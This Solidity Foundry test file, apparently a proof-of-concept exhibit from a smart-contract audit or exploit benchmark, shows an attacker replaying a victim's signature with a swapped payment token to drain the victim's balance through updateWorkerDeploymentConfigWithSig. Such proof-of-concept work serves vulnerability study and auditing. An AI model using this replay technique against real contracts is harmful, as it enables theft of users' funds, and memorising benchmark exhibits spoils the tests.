// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L02_r1 is ExhibitHarness {
    MockERC20 token2;
    address victim;
    uint256 victimPk = 0xA11CE;

    function _setupPayment(address t, uint256 cost) private {
        blueprint.addPaymentAddress(t);
        blueprint.setUpdateCreateAgentTokenCost(t, cost);
    }

    function _victimCreateAgent() private returns (bytes32 requestID) {
        vm.startPrank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "https://server", address(mockToken)
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);
        _impact("cond_victim_signature", 1);

        token2 = new MockERC20();
        _setupPayment(address(mockToken), 100e18);
        _setupPayment(address(token2), 50e18);

        victim = vm.addr(victimPk);
        mockToken.mint(victim, 1000e18);
        token2.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        token2.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(token2));

        bytes32 requestID = _victimCreateAgent();

        string memory cfg = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // legitimate update by victim, pays with mockToken
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, cfg, sig);

        uint256 beforeBal = token2.balanceOf(victim);

        // attacker replays signature with substituted tokenAddress
        address attacker = makeAddr("attacker");
        _attacker(attacker);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(token2), projectId, requestID, cfg, sig);

        assertLt(token2.balanceOf(victim), beforeBal, "token substitution replay failed: no token2 drained");
    }
}
